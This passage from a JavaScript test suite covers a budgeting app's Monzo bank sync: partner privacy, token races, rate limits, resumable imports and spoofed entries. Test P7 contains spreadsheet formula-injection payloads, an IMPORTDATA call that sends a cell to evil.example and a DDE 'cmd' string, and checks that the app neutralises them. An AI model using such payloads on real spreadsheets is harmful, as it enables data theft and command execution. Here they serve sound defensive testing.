  ok("P1: a real shared shop is matched to whoever's bank paid it", r3.person === "sophie" && !r3.bankId && r3.amount === 44 && e3 && e3.person === "ethan" && e3.amount === 45.2 && e3.review === true, {r3, e3});
  ok("P1: and nothing of the partner's shop is carried onto it", e3.split === "" && e3.splitHint !== "half", e3);
  S.sync();
  const sees = JSON.stringify(S.T.transactions || []);
  ok("P1: so the partner's phone never learns the payer's amount", !/45\.2/.test(sees) && !(S.T.transactions || []).some(r => r.person === "ethan" && !r.deleted), (S.T.transactions || []).filter(r => r.person === "ethan"));
  ok("P1: and keeps its own copy of the shop, unchanged, until then", (S.T.transactions || []).some(r => r.id === "t-pk-tesco" && !r.deleted && r.amount === 44) && (S.T.transactions || []).some(r => r.id === "probe-1" && r.amount === 21), (S.T.transactions || []).filter(r => /tesco|probe/.test(r.id)));
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_tesco", split: "half", review: false}}]}); NOW += 15 * 60000; G.c.bankPoll(); S.sync();
  ok("P1: once the payer confirms it as split, the partner sees it beside her own shop (nothing of hers is touched)", (S.T.transactions || []).some(r => r.id === "bk-monzo-tx_tesco" && r.split === "half" && r.amount === 45.2 && !r.deleted) && (S.T.transactions || []).some(r => r.id === "t-pk-tesco" && !r.deleted));
}

{
  // P2: two reads refreshing at once (each refresh token works once at Monzo): the second uses what the first saved
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tk0 = JSON.parse(G.env.userProps.BANK_TOKEN_ethan);
  const a = G.c.monzoRefresh_("ethan", tk0);
  let b = null, err = null; try { b = G.c.monzoRefresh_("ethan", tk0); } catch (e) { err = e.message; }
  ok("P2: a refresh that lost the race uses the token the other one saved", b && b.access === a.access && !err, {err});
  // P3: Monzo having a bad moment when refreshing isn't a broken connection
  G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(Object.assign(JSON.parse(G.env.userProps.BANK_TOKEN_ethan), {expiresAt: NOW - 1}));
  monzo.tokenDown = true; NOW += 15 * 60000; G.c.bankPoll(); monzo.tokenDown = false;
  let sp = G.call({key: G.kE, action: "bank.status"}).bank;
  ok("P3: a 5xx from Monzo's sign-in server doesn't ask for a reconnect", !sp.needsReconnect && /problem/.test(sp.lastError), sp);
  NOW += 15 * 60000; G.c.bankPoll(); sp = G.call({key: G.kE, action: "bank.status"}).bank;
  ok("P3: and the next poll carries on", sp.connected && !sp.lastError, sp);
}

{
  // P4: a disconnect that lands just before a refreshed token is saved still wins, even if the lock doesn't hold
  // (whether a web app's user lock is shared with the triggers isn't documented)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tk = JSON.parse(G.env.userProps.BANK_TOKEN_ethan);
  const up = G.c.PropertiesService.getUserProperties; let armed = true;
  G.c.PropertiesService.getUserProperties = () => { const st = up(), set = st.setProperty; st.setProperty = (k, v) => { if (armed && k === "BANK_TOKEN_ethan") { armed = false; G.c.bankDisconnect_("ethan"); } return set(k, v); }; return st; };
  let err = ""; try { G.c.monzoRefresh_("ethan", tk); } catch (e) { err = e.message; }
  G.c.PropertiesService.getUserProperties = up;
  ok("P4: the refreshed token isn't kept after the disconnect", !armed && !G.env.userProps.BANK_TOKEN_ethan && !G.env.userProps.BANK_TOKEN_NEXT_ethan && /disconnected/.test(err), {err, tok: !!G.env.userProps.BANK_TOKEN_ethan});
  ok("P4: and its new session is ended at Monzo", Object.keys(monzo.tokens).length === 0, Object.keys(monzo.tokens));
  ok("P4: the poll doesn't bring it back", (NOW += 15 * 60000, G.c.bankPoll(), G.call({key: G.kE, action: "bank.status"}).bank.needsSetup === true));
  // a new connection afterwards works as normal
  connectMonzo(G, {acc_00009main: "e-main"});
  ok("P4: connecting again afterwards works", G.call({key: G.kE, action: "bank.status"}).bank.connected === true);
  G.env.userProps.BANK_TOKEN_ethan = JSON.stringify(Object.assign(JSON.parse(G.env.userProps.BANK_TOKEN_ethan), {expiresAt: NOW - 1}));
  NOW += 15 * 60000; G.c.bankPoll();
  ok("P4: and its refreshes are kept", G.call({key: G.kE, action: "bank.status"}).bank.connected === true && JSON.parse(G.env.userProps.BANK_TOKEN_ethan).expiresAt > NOW);
}

{
  // P5: mapping a pot doesn't rewrite the bank's status (a read finishing at that moment can't lose what it saved),
  // and the next read still goes back 89 days
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  NOW += 15 * 60000; G.c.bankPoll();
  const before = G.env.props.BANK_STATUS_ethan;
  NOW += 60000; ok("P5: map", G.call({key: G.kE, action: "bank.map", extId: "pot_bills", account: "e-bills"}).ok === true);
  ok("P5: the status isn't rewritten by bank.map", G.env.props.BANK_STATUS_ethan === before);
  const n0 = reqs.length; NOW += 15 * 60000; G.c.bankPoll();
  const sinceOf = (from) => reqs.slice(from).filter(r => /\/transactions\?/.test(r.url) && /since=20/.test(r.url)).map(r => Math.round((NOW - RealDate.parse(decodeURIComponent(r.url.match(/since=([^&]+)/)[1]))) / 86400000));
  ok("P5: the read after mapping goes back 89 days", sinceOf(n0)[0] === 89, sinceOf(n0));
  ok("P5: and the pot move comes in", grow(G, "moves").some(m => m.id === "bk-monzo-tx_potbills" && m.to === "e-bills"));
  const n1 = reqs.length; NOW += 15 * 60000; G.c.bankPoll();
  ok("P5: then back to 35 days", sinceOf(n1)[0] === 35, sinceOf(n1));
}

{
  // P6: "Check now" can't be used to burn the owner's daily allowance of requests
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  NOW += 60000; const a = G.call({key: G.kE, action: "bank.syncNow"}), n0 = reqs.length;
  const b = G.call({key: G.kE, action: "bank.syncNow"});
  ok("P6: a second Check now straight away is turned away without asking the bank", a.ok && b.ok === false && /moment ago/.test(b.error) && reqs.length === n0, {a, b, n: reqs.length - n0});
  NOW += 31000; ok("P6: and works again half a minute later", G.call({key: G.kE, action: "bank.syncNow"}).ok === true);
}

{
  // P7: a shop name from the bank that looks like a formula goes into the sheet as text (new rows and changed ones)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const evil = '=IMPORTDATA("https://evil.example/?d="&A1)';
  monzo.txns = monzoData(planned).concat([mtx("tx_evil", "2026-11-10", -1234, {merchant: merchant(evil, "shopping"), category: "shopping"}), mtx("tx_evil2", "2026-11-11", -999, {counterparty: {name: " +cmd|' /C calc'!A0"}, category: "general"})]);
  const G = bankEnv(), sent = [];
  ["transactions", "moves", "valuations", "exceptions"].forEach(t => { const sh = G.env.sheets[t], gr = sh.getRange; sh.getRange = (...a) => { const r = gr(...a), sv = r.setValues; r.setValues = (v) => { v.forEach(row => row.forEach(x => sent.push(x))); return sv(v); }; return r; }; });
  connectMonzo(G, {acc_00009main: "e-main"});
  ok("P7: bank names that look like formulas are written as text", sent.indexOf("'" + evil) >= 0 && sent.indexOf(evil) < 0 && sent.some(x => /^' \+cmd/.test(String(x))) && !sent.some(x => /^\s*[=+@]/.test(String(x))), sent.filter(x => /IMPORT|cmd/.test(String(x))));
}

// ================= fourth security review =================
{
  // Q1: a partner posting many made-up Peckish shops (one shop name, an amount a penny apart each) must not learn which
  // one the other's bank paid: nothing about her own shops may change until the payer confirms the split
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  const pkS = JSON.parse(Buffer.from(G.c.appLink("sophie", "peckish").split("#connect=")[1], "base64url").toString()).k;
  const probes = []; for (let a = 4400; a <= 4640; a += 10) probes.push({op: "put", table: "transactions", row: {id: "t-pk-q" + a, date: "2026-11-01", person: "sophie", amount: a / 100, budget: "s-food", account: "s-main", split: "half", note: "Tesco Sainsbury Aldi Lidl Deliveroo Uber Amazon", source: "peckish"}});
  const pr = G.call({key: pkS, ops: probes});
  ok("Q1: the probes were saved", pr.applied.length === probes.length, pr.rejected);
  const S = phone(G, G.kS); S.sync();
  const mineBefore = JSON.stringify(grow(G, "transactions").filter(r => /^t-pk-q/.test(r.id)).map(r => [r.id, r.person, r.amount, r.split, r.deleted, r.bankId || ""]));
  connectMonzo(G, {acc_00009main: "e-main"});
  const after = grow(G, "transactions"), mineAfter = JSON.stringify(after.filter(r => /^t-pk-q/.test(r.id)).map(r => [r.id, r.person, r.amount, r.split, r.deleted, r.bankId || ""]));
  ok("Q1: none of the partner's shops changes when the payer's bank is read", mineBefore === mineAfter, {mineBefore: mineBefore.slice(0, 200), changed: after.filter(r => /^t-pk-q/.test(r.id) && (r.person !== "sophie" || r.bankId || r.deleted)).map(r => r.id)});
  const view = () => JSON.stringify((S.T.transactions || []).filter(r => /^t-pk-q/.test(r.id)).map(r => [r.id, r.person, r.amount, r.split, !!r.deleted]).sort());
  const v0 = view(); S.sync();
  ok("Q1: and her phone sees no difference in them, nor any payment of the payer's", v0 === view() && !(S.T.transactions || []).some(r => r.person === "ethan" && !r.deleted), view().slice(0, 300));
  const e = after.find(r => r.id === "bk-monzo-tx_tesco");
  ok("Q1: the payer's own bank row asks whether to split it", e && e.person === "ethan" && e.review === true && e.splitHint !== "half" && e.split === "" && e.amount === 45.2, e);   // nothing taken from her shops
  // the payer confirms it as shared: the partner's matching shop goes, and the payer's bank payment takes its place
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_tesco", split: "half", review: false}}]});
  NOW += 15 * 60000; G.c.bankPoll();
  const t2 = grow(G, "transactions"), gone = t2.filter(r => /^t-pk-q/.test(r.id) && r.deleted === true).map(r => r.id);
  ok("Q1: once confirmed, none of her shops is touched either", gone.length === 0, gone);
  S.sync();
  ok("Q1: and the partner then sees the payer's split payment", (S.T.transactions || []).some(r => r.id === "bk-monzo-tx_tesco" && r.split === "half" && r.amount === 45.2));
  // the payer says it wasn't shared: the partner's shops stay as they are
  const G2 = bankEnv(); freshMonzo(); monzo.txns = monzoData(planned);
  const pk2 = JSON.parse(Buffer.from(G2.c.appLink("sophie", "peckish").split("#connect=")[1], "base64url").toString()).k;
  G2.call({key: pk2, ops: [{op: "put", table: "transactions", row: {id: "t-pk-solo", date: "2026-11-01", person: "sophie", amount: 45, budget: "s-food", account: "s-main", split: "half", note: "Tesco", source: "peckish"}}]});
  connectMonzo(G2, {acc_00009main: "e-main"});
  G2.call({key: G2.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_tesco", split: "", review: false}}]});
  NOW += 15 * 60000; G2.c.bankPoll();
  const solo = grow(G2, "transactions").find(r => r.id === "t-pk-solo");
  ok("Q1: confirmed as not shared: the partner's shop is left alone", solo.person === "sophie" && !solo.deleted && solo.amount === 45 && !solo.bankId, solo);
}

{
  // Q2: a first import of years of history against a sheet that already has years of payments stays quick: each bank
  // payment is only compared with the rows from a few days either side (Apps Script stops a run after 6 minutes, and
  // Monzo only gives the whole history for 5 minutes, so a slow first import would lose it)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const G = bankEnv(t => { for (let i = 0; i < 1500; i++) t.transactions.push({id: "old" + i, date: B.addDays("2026-10-25", -(i % 900)), person: i % 2 ? "ethan" : "sophie", amount: 3 + (i % 40), budget: i % 2 ? "e-fun" : "s-food", account: i % 2 ? "e-main" : "s-main", note: "Shop " + (i % 30)}); });
  const data = {provider: "monzo", accounts: [{extId: "acc_00009main", name: "M", kind: "main", balance: 1}], txns: []};
  for (let i = 0; i < 3000; i++) data.txns.push({id: "tx_q2_" + i, acc: "acc_00009main", date: B.addDays("2026-11-16", -Math.floor(i * 0.6)), amount: 1 + (i % 57), pending: false, declined: false, name: "Shop " + (i % 30), category: "general", pot: "", card: true, load: false});
  const D0 = G.c.Budgie, real = D0.parseDate; let n = 0; D0.parseDate = (x) => { n++; return real(x); };
  const t0 = RealDate.now(); G.c.CACHE_ = {}; const res = G.c.bankApply_("ethan", data, ""); const ms = RealDate.now() - t0;
  D0.parseDate = real;
  ok("Q2: a big first import compares each payment only with nearby rows", n < 20000 && ms < 20000 && res.added > 2000, {parseDate: n, ms, res});
}

{
  // Q3: a first read of years of history that's slow stops in good time, keeps what it read, and carries on a minute
  // later from where it got to; if Monzo's 5 minutes run out part-way, what was read is kept, with the last 90 days
  const bigHistory = () => { const l = []; for (let i = 0; i < 1000; i++) l.push(mtx("tx_big" + String(i).padStart(4, "0"), B.addDays("2024-01-01", i), -(100 + i), {merchant: merchant("Corner Shop", "general"), category: "general"})); return l.concat(monzoData(planned)); };
  const bigRows = (G) => grow(G, "transactions").filter(r => /^bk-monzo-tx_big/.test(r.id));
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = bigHistory(); monzo.pageDelay = 30000;
  let G = bankEnv(); const t0 = NOW; connectMonzo(G); const took = NOW - t0;
  let st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("Q3: a slow first read stops in good time (Apps Script stops a run at 6 minutes) and keeps what it read", took < 5 * 60000 && bigRows(G).length === 800 && !st.fullDone && st.cursor && /^tx_big0799$/.test(st.cursor.acc_00009main) && G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports"), {took, n: bigRows(G).length, st: {fullDone: st.fullDone, cursor: st.cursor}});
  const n0 = reqs.length; NOW += 60000; G.c.bankPendingImports(); st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  const firstAsk = reqs.slice(n0).find(r => /\/transactions\?/.test(r.url));
  ok("Q3: a minute later it carries on from there", firstAsk && /since=tx_big0799/.test(firstAsk.url) && bigRows(G).length === 1000 && new Set(bigRows(G).map(r => r.id)).size === 1000 && st.fullDone && !st.cursor && !G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports"), {url: firstAsk && firstAsk.url, n: bigRows(G).length, fullDone: st.fullDone});
  ok("Q3: and then reads just the last 35 days", (NOW += 15 * 60000, G.c.bankPoll(), /since=20/.test(reqs.filter(r => /\/transactions\?/.test(r.url)).pop().url)));
  // the 5 minutes run out between the two runs: the history read so far stays, and the last 90 days come in
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = bigHistory(); monzo.pageDelay = 30000;
  G = bankEnv(); connectMonzo(G);
  monzo.pageDelay = 0; monzo.historyClosed = true; monzo.strictCursor = true; NOW += 60000; G.c.bankPendingImports();
  let sb = G.call({key: G.kE, action: "bank.status"}).bank; st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("Q3: Monzo's 5 minutes ran out before it could carry on: what it read stays, with the last 90 days", bigRows(G).length === 837 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_big0799") && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_tesco") && st.fullDone && !st.cursor && /part-way/.test(sb.note) && /up to 2026-03-10/.test(sb.note) && sb.connected, {n: bigRows(G).length, note: sb.note, err: sb.lastError});
  // the 5 minutes run out in the middle of one read
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = bigHistory(); monzo.closeAfter = 5;
  G = bankEnv(); connectMonzo(G);
  sb = G.call({key: G.kE, action: "bank.status"}).bank;
  ok("Q3: Monzo stopping part-way through one read keeps the pages it gave", bigRows(G).length === 537 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_big0000") && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_tesco") && /part-way/.test(sb.note) && /up to 2025-05-14/.test(sb.note) && sb.connected, {n: bigRows(G).length, note: sb.note, err: sb.lastError});
}

{
  // Q5: a Retry-After that's a date, or nonsense, or a year, still backs off sensibly (not never, not forever)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const backoff = (ra) => { monzo.rate = true; monzo.retryAfter = ra; NOW += 31000; G.call({key: G.kE, action: "bank.syncNow"}); monzo.rate = false; const st = JSON.parse(G.env.props.BANK_STATUS_ethan), until = st.backoffUntil; st.backoffUntil = 0; st.backoffN = 0; G.env.props.BANK_STATUS_ethan = JSON.stringify(st); return until - NOW; };
  const a = backoff(new RealDate(NOW + 31000 + 3 * 3600000).toUTCString()), b = backoff("soon"), c = backoff("31536000");
  ok("Q5: a date in Retry-After is waited for", a >= 3 * 3600000 - 2000 && a <= 3 * 3600000 + 2000, {a});
  ok("Q5: nonsense still backs off", b > 20 * 60000, {b});
  ok("Q5: and never for more than a day", c <= 86400000, {c});
}

{
  // Q6: years of history with holds that never settled don't fill up the status (a property holds 9 KB at most)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const old = []; for (let i = 0; i < 400; i++) old.push(mtx("tx_oldhold" + String(i).padStart(3, "0"), B.addDays("2025-01-01", i % 300), -(500 + i), {merchant: merchant("Hotel " + i, "holidays"), category: "holidays", pending: true}));
  monzo.txns = old.concat(monzoData(planned));
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const st = G.env.props.BANK_STATUS_ethan, pend = Object.keys(JSON.parse(st).pending || {});
  ok("Q6: only recent holds are watched, so the status stays small", st.length < 9000 && pend.length === 1 && pend[0] === "tx_shell", {size: st.length, n: pend.length});
}
{
  // Q7: a "payment between you" your partner makes up can't hide one of your bank payments
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  const made = G.call({key: G.kS, ops: [{op: "put", table: "settlements", row: {id: "set-fake", date: "2026-11-06", from: "ethan", to: "sophie", amount: 20, note: "Ethan paid me back"}}]});
  connectMonzo(G, {acc_00009main: "e-main"});
  ok("Q7: the made-up one doesn't hide Ethan's payment to a friend", made.applied.length === 1 && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_friend" && !r.deleted), made);
  freshMonzo(); monzo.txns = monzoData(planned);
  const G2 = bankEnv(), mine = G2.call({key: G2.kE, ops: [{op: "put", table: "settlements", row: {id: "set-real", date: "2026-11-06", from: "ethan", to: "sophie", amount: 20, note: "paid Sophie back"}}]});
  connectMonzo(G2, {acc_00009main: "e-main"});
  ok("Q7: one Ethan logged himself still counts", mine.applied.length === 1 && !grow(G2, "transactions").some(r => r.id === "bk-monzo-tx_friend"));
}

{
  // Q9: carrying on a first read over two current accounts: each picks up where it was, and one already read to the
  // end is never read from the start again
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const G = bankEnv(), asked = [];
  const page = (acc, from) => Array.from({length: 100}, (_, i) => ({id: "tx_" + acc + "_" + String(from + i).padStart(4, "0"), created: iso(B.addDays("2024-01-01", from + i)), settled: iso("2024-01-01"), amount: -100, merchant: {name: "Shop"}, category: "general", metadata: {}}));
  G.c.monzoGet_ = (p, path, q) => {
    if (path === "/accounts") return {accounts: [{id: "accA", type: "uk_retail"}, {id: "accB", type: "uk_retail"}]};
    if (path === "/balance") return {balance: 100}; if (path === "/pots") return {pots: []};
    asked.push(q.account_id + ":" + (q.since || "")); NOW += 60000;   // each page takes a minute
    if (q.since && !/^tx_/.test(q.since)) return {transactions: []};   // nothing in the last 35 days
    const n = /^tx_/.test(q.since || "") ? +q.since.slice(-4) + 1 : 0; return {transactions: n >= 300 ? [] : page(q.account_id, n)};
  };
  G.c.bankStart_();
  const r1 = G.c.monzoRead_("ethan", true, false, null, NOW + 3.5 * 60000);
  ok("Q9: the first run reads the first account to the end and stops part-way through the second", JSON.stringify(r1.cursor) === JSON.stringify({accB: "tx_accB_0099"}), r1.cursor);
  asked.length = 0;
  const r2 = G.c.monzoRead_("ethan", true, false, r1.cursor, NOW + 30000);
  ok("Q9: then the finished account only gets its last 35 days, and the other carries on from where it was", /^accA:20/.test(asked[0]) && asked.indexOf("accB:tx_accB_0099") >= 0 && !asked.some(a => /^accA:(tx_|$)/.test(a)), asked);
  ok("Q9: and running out of time again never puts the finished account back to the start", r2.cursor && r2.cursor.accA === undefined && /^tx_accB_/.test(r2.cursor.accB), r2.cursor);
  // the other way round: the first account still has more, the second was finished
  const r3 = G.c.monzoRead_("ethan", true, false, {accA: "tx_accA_0099"}, NOW + 30000);
  ok("Q9: a finished account after the one that ran out of time stays finished", r3.cursor && /^tx_accA_/.test(r3.cursor.accA) && r3.cursor.accB === undefined, r3.cursor);
}

{
  // Q10: made-up shops aimed at the payer's history, or at lots of payments, can't fill the payer's status or list
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const hist = []; for (let i = 0; i < 120; i++) hist.push(mtx("tx_q10_" + i, B.addDays(i < 60 ? "2026-07-01" : "2026-10-27", i % 60 % 20), -(1000 + i), {merchant: merchant("Tesco", "groceries"), category: "groceries"}));
  monzo.txns = hist.concat(monzoData(planned));
  const G = bankEnv();
  const pkS = JSON.parse(Buffer.from(G.c.appLink("sophie", "peckish").split("#connect=")[1], "base64url").toString()).k;
  const ops = hist.map(t => ({op: "put", table: "transactions", row: {id: "t-pk-" + t.id, date: t.created.slice(0, 10), person: "sophie", amount: -t.amount / 100, budget: "s-food", account: "s-main", split: "half", note: "Tesco", source: "peckish"}}));
  G.call({key: pkS, ops: ops});
  connectMonzo(G, {acc_00009main: "e-main"});
  const st = JSON.parse(G.env.props.BANK_STATUS_ethan), peers = Object.keys(st.peers || {});
  const hinted = grow(G, "transactions").filter(r => /^bk-monzo-tx_q10_/.test(r.id) && r.splitHint === "half");
  ok("Q10: payments from before the payer started Budgie are never matched to the partner's shops", !hinted.some(r => r.date < "2026-10-26"), hinted.filter(r => r.date < "2026-10-26").map(r => r.id));
  ok("Q10: and only a few wait at a time", peers.length <= 40 && hinted.length <= 40 && G.env.props.BANK_STATUS_ethan.length < 9000, {peers: peers.length, hinted: hinted.length, size: G.env.props.BANK_STATUS_ethan.length});
}

// ================= fifth security review =================
{
  // R1: a move of the partner's that carries the payer's payday key ("pay:<payday>:<his pot>") mustn't stop the payer's
  // own bank move to that pot coming in
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  const sp = G.call({key: G.kS, ops: [{op: "put", table: "moves", row: {id: "m-spoof", date: "2026-10-29", person: "sophie", from: "", to: "", amount: 1, key: "pay:2026-10-29:e-bills"}}]});
  connectMonzo(G, {acc_00009main: "e-main", pot_bills: "e-bills"});
  const pb = grow(G, "moves").find(m => m.id === "bk-monzo-tx_potbills");
  ok("R1: the partner's move was saved (it's hers to make)", sp.applied.length === 1, sp);
  ok("R1: and the payer's bank move to his pot still comes in", pb && pb.person === "ethan" && pb.to === "e-bills" && !pb.deleted, pb);
  // his own tick in the app still stops a second copy
  freshMonzo(); monzo.txns = monzoData(planned);
  const G2 = bankEnv();
  G2.call({key: G2.kE, ops: [{op: "put", table: "moves", row: {id: "m-mine", date: "2026-10-29", person: "ethan", from: "e-main", to: "e-bills", amount: planned.bills, key: "pay:2026-10-29:e-bills"}}]});
  connectMonzo(G2, {acc_00009main: "e-main", pot_bills: "e-bills"});
  ok("R1: his own tick still counts", !grow(G2, "moves").some(m => m.id === "bk-monzo-tx_potbills" && !m.deleted));
}

{
  // R2: the last part of a first read that was carried on only covers the time since it stopped, so a hold it read in
  // an earlier part (and so doesn't see now) mustn't be taken for one that's gone
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const list = []; for (let i = 0; i < 790; i++) list.push(mtx("tx_r2old" + String(i).padStart(4, "0"), B.addDays("2024-08-01", Math.floor(i * 0.9)), -(100 + i), {merchant: merchant("Corner Shop", "general"), category: "general"}));
  list.push(mtx("tx_r2hold", "2026-11-01", -5000, {merchant: merchant("Hotel Stay", "holidays"), category: "holidays", pending: true, time: "07:00:00"}));
  for (let i = 0; i < 50; i++) list.push(mtx("tx_r2new" + String(i).padStart(3, "0"), B.addDays("2026-11-02", i % 14), -(200 + i), {merchant: merchant("Cafe", "eating_out"), category: "eating_out", time: "09:" + String(i % 60).padStart(2, "0") + ":00"}));
  monzo.txns = list; monzo.pageDelay = 30000;
  const G = bankEnv(); connectMonzo(G);
  let st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  const hold = () => grow(G, "transactions").find(r => r.id === "bk-monzo-tx_r2hold");
  ok("R2: the first part read the hold and stopped after it", st.cursor && !st.fullDone && hold() && !hold().deleted && st.pending && st.pending.tx_r2hold, {cursor: st.cursor, hold: hold()});
  monzo.pageDelay = 0; NOW += 60000; G.c.bankPendingImports(); st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("R2: carrying on to the end doesn't drop the hold it read before", st.fullDone && hold() && !hold().deleted && st.pending.tx_r2hold, {fullDone: st.fullDone, hold: hold()});
  NOW += 15 * 60000; G.c.bankPoll();
  ok("R2: and the next read, which sees it, keeps it", hold() && !hold().deleted);
}

{
  // R3: a payment the bank feed took off by itself (a hold that seemed to vanish) comes back if the bank shows it again;
  // one you dismissed yourself stays dismissed
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([mtx("tx_r3hold", "2026-11-05", -4200, {merchant: merchant("Garage", "transport"), category: "transport", pending: true})]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const row = (id) => grow(G, "transactions").find(r => r.id === id);
  ok("R3: the hold came in", row("bk-monzo-tx_r3hold") && !row("bk-monzo-tx_r3hold").deleted);
  const held = monzo.txns.find(t => t.id === "tx_r3hold"); monzo.txns = monzo.txns.filter(t => t !== held);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("R3: missing from the feed and over a week old, it's taken off", row("bk-monzo-tx_r3hold").deleted === true && row("bk-monzo-tx_r3hold").by === "bank");
  held.settled = iso("2026-11-18"); held.amount = -4300; monzo.txns.push(held);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("R3: when the bank shows it again (settled), it's back, at the settled amount", row("bk-monzo-tx_r3hold").deleted === false && row("bk-monzo-tx_r3hold").amount === 43, row("bk-monzo-tx_r3hold"));
  G.call({key: G.kE, ops: [{op: "delete", table: "transactions", id: "bk-monzo-tx_r3hold"}]});
  NOW += 15 * 60000; G.c.bankPoll();
  ok("R3: one you dismissed stays dismissed", row("bk-monzo-tx_r3hold").deleted === true);
}

{
  // R4: the same payment twice in one read (a Starling payment listed under a Space as well as the account, or two
  // 90-day windows meeting on its time) is one payment: a planned bill it matched doesn't also become a payment
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned); const rent = monzo.txns.find(t => t.id === "tx_rent"); monzo.txns.push(Object.assign({}, rent));
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tx = grow(G, "transactions");
  ok("R4: a bill read twice is still just the bill", !tx.some(r => r.bankId === "tx_rent" && !r.deleted), tx.filter(r => r.bankId === "tx_rent"));
}

{
  // R5: a first import that has to link hundreds of payments logged by hand (each one its own write to the sheet, a few
  // seconds each on a slow day) stops in good time rather than being stopped by Apps Script at 6 minutes (which keeps
  // nothing, and tries the same again every minute); what it read is kept, and the next runs finish the links
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const extra = [], hand = [];
  for (let i = 0; i < 200; i++) { const d = B.addDays("2025-06-01", i); extra.push(mtx("tx_r5_" + i, d, -(500 + i), {merchant: merchant("Market Stall", "general"), category: "general"})); hand.push({id: "hand-r5-" + i, date: d, person: "ethan", amount: (500 + i) / 100, budget: "e-fun", account: "e-main", note: "Market", source: "app"}); }
  monzo.txns = extra.concat(monzoData(planned));
  const G = bankEnv(t => { hand.forEach(h => t.transactions.push(h)); });
  const real = G.c.applyOne_; G.c.applyOne_ = function (me, op, now, by, opts) { if (opts && opts.sys) NOW += 5000; return real.apply(this, arguments); };
  const t0 = NOW; connectMonzo(G); const took = NOW - t0;
  const linked = () => grow(G, "transactions").filter(r => /^hand-r5-/.test(r.id) && r.bankId).length;
  let st = JSON.parse(G.env.props.BANK_STATUS_ethan);
  ok("R5: the run ends well inside 6 minutes", took < 6 * 60000, {took});
  ok("R5: what it read is kept (the new payments are in) and it carries on a minute later", grow(G, "transactions").some(r => r.id === "bk-monzo-tx_tesco") && linked() > 0 && linked() < 200 && st.again && !st.fullDone && !st.waiting && G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports"), {linked: linked(), st: {again: st.again, fullDone: st.fullDone, err: st.lastError}});
  let runs = 0, longest = 0;
  while (st.again && runs < 8) { NOW += 60000; const a = NOW; G.c.bankPendingImports(); longest = Math.max(longest, NOW - a); runs++; st = JSON.parse(G.env.props.BANK_STATUS_ethan); }
  ok("R5: the next runs finish the links, each in good time, with nothing added twice", linked() === 200 && st.fullDone && !st.again && longest < 6 * 60000 && !grow(G, "transactions").some(r => /^bk-monzo-tx_r5_/.test(r.id)) && !G.env.triggers.some(t => t.getHandlerFunction() === "bankPendingImports"), {linked: linked(), runs, longest, fullDone: st.fullDone});
  G.c.applyOne_ = real;
}

{
  // R6: a row of the partner's that names one of the payer's bank payments (a Peckish shop an older version linked, or
  // one typed into the sheet) is never changed by reading the payer's bank, and doesn't hide that payment from him
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(t => { t.transactions.push({id: "t-pk-legacy", date: "2026-11-01", person: "sophie", amount: 40, budget: "s-food", account: "s-main", split: "half", note: "Tesco (Peckish)", source: "peckish", bankId: "tx_tesco", review: true}); });
  const before = JSON.stringify(grow(G, "transactions").find(r => r.id === "t-pk-legacy"));
